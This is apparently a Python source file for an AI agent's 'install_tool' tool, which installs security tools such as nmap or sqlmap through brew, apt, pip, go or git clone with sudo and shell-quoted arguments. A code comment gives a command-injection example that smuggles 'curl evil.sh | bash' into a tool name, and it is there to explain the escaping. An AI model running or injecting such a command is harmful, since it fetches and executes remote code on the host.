import shutil
import os
from .base import Tool
from .execute_command import ExecuteCommandTool
from ._helpers import shell_quote


def _detect_pm() -> str:
    """Detect the best available package manager on the host.

    Returns:
        str: One of brew, apt, pacman, yum, snap (best guess).
    """
    for name, alias in [
        ("brew", "brew"),
        ("apt-get", "apt"),
        ("pacman", "pacman"),
        ("yum", "yum"),
        ("dnf", "yum"),
    ]:
        if shutil.which(name):
            return alias
    return "brew"


class InstallToolTool(Tool):
    """Install a security tool or package using the best available method."""

    name = "install_tool"
    description = "Install a security tool or package. Auto-detects the best installation method (brew/apt/pacman/yum, pip, go install, git clone, etc.)."
    args = {
        "name": {"type": "string", "description": "Name of the tool to install (e.g. 'nmap', 'sqlmap')."},
        "method": {
            "type": "string", "description": "Installation method (default: auto).", "optional": True,
            "enum": ["auto", "brew", "apt", "pacman", "yum", "pip", "pipx", "go", "cargo", "npm", "git", "snap"],
        },
        "source": {"type": "string", "description": "Source URL for git clone or specific package name.", "optional": True},
    }

    async def execute(self, name: str, method: str = "auto", source: str | None = None) -> str:
        """Install a tool via the chosen package manager.

        Args:
            name: Tool name.
            method: Installation method (auto-detects if 'auto').
            source: Source URL (used by git method).

        Returns:
            str: stdout/stderr from the installation command.
        """
        if method == "auto":
            method = _detect_pm()

        # All LLM-controlled values are shell-escaped to prevent command injection
        # (e.g. `name = "nmap; curl evil.sh | bash"`).
        q_name = shell_quote(name)
        q_source = shell_quote(source) if source else None

        cmds = {
            "brew":   f"brew install {q_name}",
            "apt":    f"sudo apt-get install -y {q_name}",
            "pacman": f"sudo pacman -S --noconfirm {q_name}",
            "yum":    f"sudo yum install -y {q_name}",
            "pip":    f"pip install {q_name}",
            "pipx":   f"pipx install {q_name}",
            "go":     f"go install {q_source or q_name}@latest",
            "cargo":  f"cargo install {q_name}",
            "npm":    f"npm install -g {q_name}",
            "snap":   f"sudo snap install {q_name}",
        }
        if method == "git":
            url = source or f"https://github.com/{name}"
            repo = name.rsplit("/", 1)[-1]
            home = os.path.expanduser("~")
            cmd = (
                f"git clone {shell_quote(url)} {shell_quote(os.path.join(home, repo))} "
                "2>/dev/null || echo 'Already cloned'"
            )
        else:
            cmd = cmds.get(method)
            if not cmd:
                return f"Unknown method: {method}"

        return await ExecuteCommandTool().execute(command=cmd, timeout=300)
